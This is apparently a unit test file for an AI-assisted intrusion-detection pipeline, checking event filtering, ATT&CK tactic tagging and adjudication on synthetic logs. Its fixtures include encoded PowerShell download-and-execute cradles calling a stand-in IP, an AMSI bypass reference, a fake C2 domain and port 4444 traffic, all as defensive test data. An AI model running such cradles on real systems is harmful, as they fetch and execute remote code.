from __future__ import annotations

import base64
import unittest
from pathlib import Path

from submission_agent.config import DEFAULT_ANALYZER, PipelineConfig, RuntimeEnv
from submission_agent.context.assembler import render_evidence_bundle_with_groups
from submission_agent.context.skills import select_skills_for_scenario
from submission_agent.detectors.ta_semantics import build_semantic_ta_pool
from submission_agent.detectors.universal_rules import evaluate_universal_rules
from submission_agent.env.cluster_ranking import build_cluster_card
from submission_agent.env.graph_builder import EntityCluster, ProcessNode, ScenarioEntityGraph
from submission_agent.env.witness_extractor import (
    cap_physical_ids,
    classify_process_events,
    is_noisy_core_module_load,
)
from submission_agent.llm.budget import BudgetTracker
from submission_agent.llm.client import OpenAICompatClient
from submission_agent.llm.router import ModelRouter, StructuredCallResult
from submission_agent.llm.structured import validate_role_output
from submission_agent.orchestration.cluster_selection import is_corroborated_deterministic_stage
from submission_agent.orchestration.nodes.adjudicate import (
    _collect_protected_lifecycle_ids,
    adjudicate_node,
)
from submission_agent.orchestration.state import (
    InvestigationProposal,
    InvestigationState,
    ScenarioRunContext,
)
from submission_agent.schema import CandidateHit, NormalizedEvent
from submission_agent.tools.basket import EvidenceBasket
from submission_agent.tools.forensic_tools import ForensicToolbox


def _b64_utf16le(script: str) -> str:
    return base64.b64encode(script.encode("utf-16-le")).decode("ascii")


class TestV13Features(unittest.TestCase):
    def test_v13_version_contract(self) -> None:
        self.assertEqual(DEFAULT_ANALYZER, "aptagent_v14")
        cfg = PipelineConfig.load()
        self.assertEqual(cfg.analyzer, "aptagent_v14")

    def test_v13_core_witness_noise_filters_and_mscoreei_preservation(self) -> None:
        graph = ScenarioEntityGraph("v13-witness")
        node = ProcessNode(
            key="wks01:p1",
            host="wks01",
            image=r"C:\Windows\ADFS\Microsoft.IdentityServer.ServiceHost.exe",
            create_ts=100.0,
            is_create_seed=True,
        )
        ev_create = NormalizedEvent(
            physical_id="c1",
            filepath="sysmon.xml",
            linenumber=1,
            source_type="sysmon",
            host="wks01",
            timestamp=100.0,
            event_type="Sysmon:1",
            action="1",
            image_path=node.image,
        )
        ev_self = NormalizedEvent(
            physical_id="m_self",
            filepath="sysmon.xml",
            linenumber=2,
            source_type="sysmon",
            host="wks01",
            timestamp=100.1,
            event_type="Sysmon:7",
            action="7",
            image_path=node.image,
            target_path=node.image,
        )
        ev_ntdll = NormalizedEvent(
            physical_id="m_ntdll",
            filepath="sysmon.xml",
            linenumber=3,
            source_type="sysmon",
            host="wks01",
            timestamp=100.2,
            event_type="Sysmon:7",
            action="7",
            image_path=node.image,
            target_path=r"C:\Windows\System32\ntdll.dll",
        )
        ev_ni = NormalizedEvent(
            physical_id="m_ni",
            filepath="sysmon.xml",
            linenumber=4,
            source_type="sysmon",
            host="wks01",
            timestamp=100.3,
            event_type="Sysmon:7",
            action="7",
            image_path=node.image,
            target_path=r"C:\Windows\assembly\NativeImages_v4.0\mscorlib.ni.dll",
        )
        ev_mscoreei = NormalizedEvent(
            physical_id="m_mscoreei",
            filepath="sysmon.xml",
            linenumber=5,
            source_type="sysmon",
            host="wks01",
            timestamp=100.4,
            event_type="Sysmon:7",
            action="7",
            image_path=node.image,
            target_path=r"C:\Windows\System32\mscoreei.dll",
        )
        ev_ecar_kbase = NormalizedEvent(
            physical_id="m_ecar_kb",
            filepath="ecar.json",
            linenumber=6,
            source_type="ecar",
            host="wks01",
            timestamp=100.5,
            event_type="eCAR:MODULE:LOAD",
            action="LOAD",
            image_path=node.image,
            target_path=r"C:\Windows\System32\kernelbase.dll",
        )
        ev_tmp = NormalizedEvent(
            physical_id="f_tmp",
            filepath="sysmon.xml",
            linenumber=7,
            source_type="sysmon",
            host="wks01",
            timestamp=101.0,
            event_type="Sysmon:11",
            action="11",
            image_path=node.image,
            target_path=r"C:\Users\alice\AppData\Local\Temp\abc.cmdline",
        )
        ev_bat = NormalizedEvent(
            physical_id="f_bat",
            filepath="sysmon.xml",
            linenumber=8,
            source_type="sysmon",
            host="wks01",
            timestamp=101.1,
            event_type="Sysmon:11",
            action="11",
            image_path=node.image,
            target_path=r"C:\Users\Public\run.bat",
        )
        ev_dns_local = NormalizedEvent(
            physical_id="d_loc",
            filepath="sysmon.xml",
            linenumber=9,
            source_type="sysmon",
            host="wks01",
            timestamp=101.2,
            event_type="Sysmon:22",
            action="22",
            image_path=node.image,
            domain="ctldl.windowsupdate.com",
        )
        ev_dns_rare = NormalizedEvent(
            physical_id="d_rare",
            filepath="sysmon.xml",
            linenumber=10,
            source_type="sysmon",
            host="wks01",
            timestamp=101.3,
            event_type="Sysmon:22",
            action="22",
            image_path=node.image,
            domain="c2.evil-example.net",
        )
        ev_flow_rpc = NormalizedEvent(
            physical_id="fl_135",
            filepath="sysmon.xml",
            linenumber=11,
            source_type="sysmon",
            host="wks01",
            timestamp=102.0,
            event_type="Sysmon:3",
            action="3",
            image_path=node.image,
            dst_ip="10.0.0.5",
            dst_port="135",
        )
        ev_flow_eph = NormalizedEvent(
            physical_id="fl_eph",
            filepath="sysmon.xml",
            linenumber=12,
            source_type="sysmon",
            host="wks01",
            timestamp=102.1,
            event_type="Sysmon:3",
            action="3",
            image_path=node.image,
            dst_ip="10.0.0.5",
            dst_port="52341",
        )
        ev_flow_smb = NormalizedEvent(
            physical_id="fl_445",
            filepath="sysmon.xml",
            linenumber=13,
            source_type="sysmon",
            host="wks01",
            timestamp=102.2,
            event_type="Sysmon:3",
            action="3",
            image_path=node.image,
            dst_ip="10.0.0.5",
            dst_port="445",
        )

        all_evs = [
            ev_create,
            ev_self,
            ev_ntdll,
            ev_ni,
            ev_mscoreei,
            ev_ecar_kbase,
            ev_tmp,
            ev_bat,
            ev_dns_local,
            ev_dns_rare,
            ev_flow_rpc,
            ev_flow_eph,
            ev_flow_smb,
        ]
        for ev in all_evs:
            graph.events[ev.physical_id] = ev
        node.create_ids = ["c1"]
        node.module_events = [ev_self, ev_ntdll, ev_ni, ev_mscoreei, ev_ecar_kbase]
        node.sysmon7_targets = {ev_mscoreei.target_path.replace("\\", "/").lower()}
        node.action_ids = ["f_tmp", "f_bat", "d_loc", "d_rare"]
        node.flow_events = [ev_flow_rpc, ev_flow_eph, ev_flow_smb]
        graph.ext_dom_total_hits["c2.evil-example.net"] = 1

        self.assertTrue(is_noisy_core_module_load(node.image, ev_self.target_path))
        self.assertTrue(is_noisy_core_module_load(node.image, ev_ni.target_path))
        self.assertFalse(is_noisy_core_module_load(node.image, ev_mscoreei.target_path))

        core, ambient = classify_process_events(graph, node, is_container=False)
        for pid in ("c1", "m_mscoreei", "m_ecar_kb", "f_bat", "d_rare", "fl_445", "fl_135", "fl_eph"):
            self.assertIn(pid, core)
        for pid in ("m_self", "m_ntdll", "m_ni", "f_tmp", "d_loc"):
            self.assertIn(pid, ambient)
            self.assertNotIn(pid, core)

        core_cont, amb_cont = classify_process_events(graph, node, is_container=True)
        for pid in ("fl_135", "fl_eph"):
            self.assertIn(pid, amb_cont)
            self.assertNotIn(pid, core_cont)

    def test_v13_cap_physical_ids_prioritizes_sensitive_5145(self) -> None:
        graph = ScenarioEntityGraph("v13-cap")
        pids: list[str] = []
        for i in range(6):
            pid = f"term-{i}"
            graph.events[pid] = NormalizedEvent(
                physical_id=pid,
                filepath="sec.xml",
                linenumber=i + 1,
                source_type="win_security",
                host="dc01",
                timestamp=100.0 + i,
                event_type="WinSec:4689",
                action="4689",
            )
            pids.append(pid)
        graph.events["smb-5145"] = NormalizedEvent(
            physical_id="smb-5145",
            filepath="sec.xml",
            linenumber=99,
            source_type="win_security",
            host="dc01",
            timestamp=200.0,
            event_type="WinSec:5145",
            action="5145",
            target_path=r"\\*\ADMIN$\PSEXESVC.exe",
        )
        pids.append("smb-5145")
        c = EntityCluster(
            cluster_id="C001",
            hosts=["dc01"],
            start_ts=100.0,
            end_ts=200.0,
            score=5.0,
            event_ids=pids,
            core_witness_ids=pids,
        )
        capped = cap_physical_ids(
            graph=graph,
            clusters=[c],
            excluded_pids=set(),
            extra_ids=[],
            must_keep_ids=[],
            max_physical_ids=3,
            apply_cohesion=False,
        )
        self.assertEqual(len(capped), 3)
        self.assertIn("smb-5145", capped)

    def test_v13_ta0005_calibration_narrowing(self) -> None:
        enc_exec = _b64_utf16le("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/a.ps1')")
        ev_exec = NormalizedEvent(
            physical_id="ps1",
            filepath="sysmon.xml",
            linenumber=1,
            source_type="sysmon",
            host="wks01",
            timestamp=100.0,
            event_type="Sysmon:1",
            action="1",
            image_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            command_line=f"powershell.exe -w hidden -ExecutionPolicy Bypass -enc {enc_exec}",
        )
        hits_exec = evaluate_universal_rules(ev_exec)
        self.assertTrue(any(h.rule_id == "EXEC_PS_ENCODED" for h in hits_exec))
        self.assertFalse(any("TA0005" in h.tactics for h in hits_exec))

        enc_amsi = _b64_utf16le("[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/b.ps1')")
        ev_amsi = NormalizedEvent(
            physical_id="ps2",
            filepath="sysmon.xml",
            linenumber=2,
            source_type="sysmon",
            host="wks01",
            timestamp=105.0,
            event_type="Sysmon:1",
            action="1",
            image_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            command_line=f"powershell.exe -enc {enc_amsi}",
        )
        hits_amsi = evaluate_universal_rules(ev_amsi)
        self.assertTrue(any("TA0005" in h.tactics for h in hits_amsi))

        sem_obf = build_semantic_ta_pool(["ps1"], events_by_id={"ps1": ev_exec}, rule_hits_by_id={"ps1": hits_exec})
        self.assertIn("TA0002", sem_obf)
        self.assertIn("TA0005", sem_obf)

        enc_ops = _b64_utf16le("&chcp.com 65001 > $null\n$exec_wrapper_str = [System.Console]::In.ReadToEnd()")
        ev_ops = NormalizedEvent(
            physical_id="ps_ops",
            filepath="sysmon.xml",
            linenumber=3,
            source_type="sysmon",
            host="wks01",
            timestamp=110.0,
            event_type="Sysmon:1",
            action="1",
            image_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            parent_image=r"C:\Windows\System32\wsmprovhost.exe",
            command_line=f"powershell.exe -EncodedCommand {enc_ops}",
        )
        sem_ops = build_semantic_ta_pool(["ps_ops"], events_by_id={"ps_ops": ev_ops}, rule_hits_by_id={})
        self.assertNotIn("TA0005", sem_ops)

    def test_v13_grouped_adjudication_and_session_and_sensor_protections(self) -> None:
        graph = ScenarioEntityGraph("v13-adj")
        graph.sensor_hosts.add("sensor-net")
        c1_pids: list[str] = []
        ev_c1_proc = NormalizedEvent(
            physical_id="p_main",
            filepath="ecar.json",
            linenumber=1,
            source_type="ecar",
            host="lnx-01",
            timestamp=100.0,
            event_type="eCAR:PROCESS:CREATE",
            action="CREATE",
            image_path="/tmp/implant",
            command_line="/tmp/implant",
        )
        graph.events["p_main"] = ev_c1_proc
        graph.rule_hits_by_id["p_main"] = [
            CandidateHit("p_main", "universal_rules", "EXEC_TEMP_SHM_BINARY", 0.90, ("TA0002", "TA0005"), "temp bin")
        ]
        graph.procs["lnx-01:p1"] = ProcessNode(
            key="lnx-01:p1",
            host="lnx-01",
            image="/tmp/implant",
            create_ts=100.0,
            create_ids=["p_main"],
            has_novel_image=True,
            rule_hits=list(graph.rule_hits_by_id["p_main"]),
        )
        c1_pids.append("p_main")

        ev_login = NormalizedEvent(
            physical_id="p_login",
            filepath="ecar.json",
            linenumber=2,
            source_type="ecar",
            host="lnx-01",
            timestamp=95.0,
            event_type="eCAR:USER_SESSION:LOGIN",
            action="LOGIN",
            user="root",
        )
        ev_anc = NormalizedEvent(
            physical_id="p_anc",
            filepath="ecar.json",
            linenumber=3,
            source_type="ecar",
            host="lnx-01",
            timestamp=96.0,
            event_type="eCAR:PROCESS:CREATE",
            action="CREATE",
            image_path="/bin/login",
        )
        graph.events["p_login"] = ev_login
        graph.events["p_anc"] = ev_anc
        c1_pids.extend(["p_login", "p_anc"])

        noise_pids: list[str] = []
        for i in range(5):
            pid = f"noise-{i}"
            graph.events[pid] = NormalizedEvent(
                physical_id=pid,
                filepath="sysmon.xml",
                linenumber=10 + i,
                source_type="sysmon",
                host="lnx-01",
                timestamp=110.0 + i,
                event_type="Sysmon:7",
                action="7",
                image_path="/usr/bin/helper",
                target_path=f"/usr/lib/libfoo{i}.so",
            )
            noise_pids.append(pid)
            c1_pids.append(pid)

        c1 = EntityCluster(
            cluster_id="C001",
            hosts=["lnx-01"],
            start_ts=95.0,
            end_ts=120.0,
            score=6.0,
            process_keys=["lnx-01:p1"],
            login_ids=["p_login"],
            ancestor_ids=["p_anc"],
            event_ids=c1_pids,
            core_witness_ids=c1_pids,
            rule_hits=list(graph.rule_hits_by_id["p_main"]),
            max_rule_score=0.90,
            has_novel_image=True,
        )

        ev_z1 = NormalizedEvent(
            physical_id="z1",
            filepath="conn.json",
            linenumber=1,
            source_type="zeek_conn",
            host="sensor-net",
            timestamp=105.0,
            event_type="zeek:conn",
            dst_ip="198.51.100.50",
            dst_port="4444",
        )
        graph.events["z1"] = ev_z1
        z_hits = [
            CandidateHit("z1", "universal_rules", "C2_SUSPICIOUS_PORT", 0.86, ("TA0011",), "c2"),
            CandidateHit("z1", "sequence_detectors", "RECON_NET_SCAN_BURST", 0.85, ("TA0043",), "scan"),
        ]
        graph.rule_hits_by_id["z1"] = z_hits
        c2 = EntityCluster(
            cluster_id="C002",
            hosts=["sensor-net"],
            start_ts=105.0,
            end_ts=110.0,
            score=5.2,
            event_ids=["z1"],
            core_witness_ids=["z1"],
            rule_hits=z_hits,
            max_rule_score=0.86,
            modalities=["zeek_conn"],
        )
        graph.clusters = [c1, c2]
        graph.cluster_by_id = {"C001": c1, "C002": c2}

        protected = _collect_protected_lifecycle_ids(graph, [c1])
        self.assertIn("p_login", protected)
        self.assertIn("p_anc", protected)
        self.assertTrue(is_corroborated_deterministic_stage(graph, c2, [c1]))

        basket = EvidenceBasket(graph)
        basket.register_visible_clusters(["C001", "C002"], is_initial=True)
        bundle_txt, group_map = render_evidence_bundle_with_groups(
            graph=graph,
            basket=basket,
            confirmed_clusters=[c1, c2],
            extra_pids=[],
            excluded_pids=set(),
            pid_to_clusters={},
            include_groups=True,
        )
        self.assertIn("EVENT GROUPS", bundle_txt)
        self.assertIn("network_sensor", bundle_txt)
        self.assertEqual(set(group_map["G1"]), set(noise_pids))

        val = validate_role_output(
            "adjudicator",
            {
                "action": "verdict",
                "verdict": "attack",
                "confirmed_clusters": ["C001"],
                "exclude_group_ids": ["g1"],
            },
            valid_clusters={"C001", "C002"},
        )
        self.assertTrue(val.ok)
        self.assertEqual(val.normalized["exclude_group_ids"], ["G1"])

        class _StubRouter(ModelRouter):
            def __init__(self, cfg: PipelineConfig) -> None:
                budget = BudgetTracker(max_budget_cny=5.0, total_time_limit_seconds=600.0)
                client = OpenAICompatClient(base_url="http://localhost:9999/v1", api_key="k", budget=budget)
                super().__init__(client=client, config=cfg, available_models=["deepseek-v4.1-flash", "glm-5.3"])

            def call_structured(self, **kwargs):
                return StructuredCallResult(
                    ok=True,
                    data={
                        "action": "finalize",
                        "verdict": "attack",
                        "confirmed_clusters": ["C001"],
                        "exclude_event_aliases": [basket.register_event("p_login")],
                        "exclude_group_ids": ["G1"],
                    },
                    response=None,
                    model="deepseek-v4.1-flash",
                    effort="low",
                    cost_cny=0.01,
                )

        cfg = PipelineConfig.load()
        ctx = ScenarioRunContext(
            scenario_name="v13-adj",
            index_path=Path("Label_Index.json"),
            data_dir=Path("data"),
            config=cfg,
            runtime_env=RuntimeEnv(
                data_path=Path("data"),
                answer_path=Path("answer"),
                openai_base_url="http://localhost:9999/v1",
                openai_api_key="k",
                openai_models=("deepseek-v4.1-flash", "glm-5.3"),
            ),
            budget=BudgetTracker(max_budget_cny=5.0, total_time_limit_seconds=600.0),
            llm_client=None,
            scenario_budget_cny=2.0,
        )
        state = InvestigationState(
            ctx=ctx,
            can_use_llm=True,
            graph=graph,
            basket=basket,
            toolbox=ForensicToolbox(graph, basket),
            router=_StubRouter(cfg),
            deterministic_clusters=[c1, c2],
            proposal=InvestigationProposal(verdict="attack", confirmed_clusters=[c1], confidence=0.9),
            rem_budget=2.0,
        )
        adjudicate_node(state)
        self.assertIn("p_main", state.final_confirmed_ids)
        self.assertIn("p_login", state.final_confirmed_ids)
        self.assertIn("p_anc", state.final_confirmed_ids)
        self.assertIn("z1", state.final_confirmed_ids)
        for npid in noise_pids:
            self.assertNotIn(npid, state.final_confirmed_ids)

    def test_v13_skills_and_winrm_decoded_visibility(self) -> None:
        skills = select_skills_for_scenario({"syslog": 50, "zeek_conn": 120}, max_skills=3)
        self.assertTrue(any(sk.skill_id == "linux_zeek_cross_source" for sk in skills))

        wrapper = "&chcp.com 65001 > $null\n$exec_wrapper_str = [System.Console]::In.ReadToEnd()\nInvoke-Expression $exec_wrapper_str"
        enc_wrapper = _b64_utf16le(wrapper)
        ev = NormalizedEvent(
            physical_id="w1",
            filepath="sysmon.xml",
            linenumber=1,
            source_type="sysmon",
            host="win01",
            timestamp=100.0,
            event_type="Sysmon:1",
            action="1",
            image_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            parent_image=r"C:\Windows\System32\wsmprovhost.exe",
            command_line=f"powershell.exe -EncodedCommand {enc_wrapper}",
        )
        line = ev.to_prompt_line(max_len=400, alias="E1")
        self.assertIn("$exec_wrapper_str", line)

        graph = ScenarioEntityGraph("v13-card")
        graph.events["w1"] = ev
        graph.procs["win01:p1"] = ProcessNode(
            key="win01:p1",
            host="win01",
            image=ev.image_path,
            parent_image=ev.parent_image,
            command_line=ev.command_line,
            create_ts=100.0,
            create_ids=["w1"],
        )
        _, card = build_cluster_card(
            graph,
            cluster_id="C001",
            hosts=["win01"],
            evs=[ev],
            pkeys=["win01:p1"],
            uniq_hits=[],
            modalities=["sysmon"],
            login_ids=[],
            has_novel_img=False,
        )
        self.assertIn("$exec_wrapper_str", card)


if __name__ == "__main__":
    unittest.main()
